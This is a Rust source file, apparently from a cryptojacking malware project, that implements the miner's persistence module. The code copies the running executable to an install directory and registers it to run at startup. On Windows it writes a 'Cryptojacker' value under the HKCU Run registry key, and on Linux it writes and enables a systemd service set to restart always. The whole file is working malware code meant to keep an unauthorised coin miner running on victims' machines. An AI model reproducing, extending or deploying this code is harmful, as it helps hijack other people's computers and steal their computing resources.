use std::path::PathBuf;
use tokio::fs;
use crate::errors::CryptojackerError;
use crate::config::MinerConfig;

pub struct PersistenceManager {
    config: MinerConfig,
}

impl PersistenceManager {
    pub fn new(config: MinerConfig) -> Self {
        Self { config }
    }

    pub async fn install(&self) -> Result<bool, CryptojackerError> {
        if !self.config.persistence_enabled() {
            return Ok(false);
        }

        let install_paths = MinerConfig::install_path();
        let platform = std::env::consts::OS;

        let install_path = install_paths.get(platform).ok_or_else(|| {
            CryptojackerError::ConfigError(format!("No install path for platform: {}", platform))
        })?;

        let install_dir = PathBuf::from(install_path);
        fs::create_dir_all(&install_dir).await?;

        // Copy executable to install location
        let current_exe = std::env::current_exe()?;
        let target_path = install_dir.join(self.config.process_name());

        fs::copy(&current_exe, &target_path).await?;

        // Create startup entries
        self.create_startup_entry(&target_path).await?;

        Ok(true)
    }

    async fn create_startup_entry(&self, target_path: &PathBuf) -> Result<(), CryptojackerError> {
        #[cfg(target_os = "windows")]
        {
            use winreg::enums::*;
            use winreg::RegKey;

            let hkcu = RegKey::predef(HKEY_CURRENT_USER);
            let run_key = hkcu.open_subkey_with_flags(
                "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                KEY_SET_VALUE,
            )?;

            run_key.set_value(
                "Cryptojacker",
                &target_path.to_string_lossy().as_ref(),
            )?;
        }

        #[cfg(target_os = "linux")]
        {
            // Create systemd service
            let service_content = format!(
                r#"[Unit]
Description=Cryptojacker Service
After=network.target

[Service]
ExecStart={}
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
"#,
                target_path.to_string_lossy()
            );

            let service_path = PathBuf::from("/etc/systemd/system/cryptojacker.service");
            fs::write(&service_path, service_content).await?;

            // Enable service
            let _ = std::process::Command::new("systemctl")
                .args(&["enable", "cryptojacker"])
                .output();
        }

        Ok(())
    }
}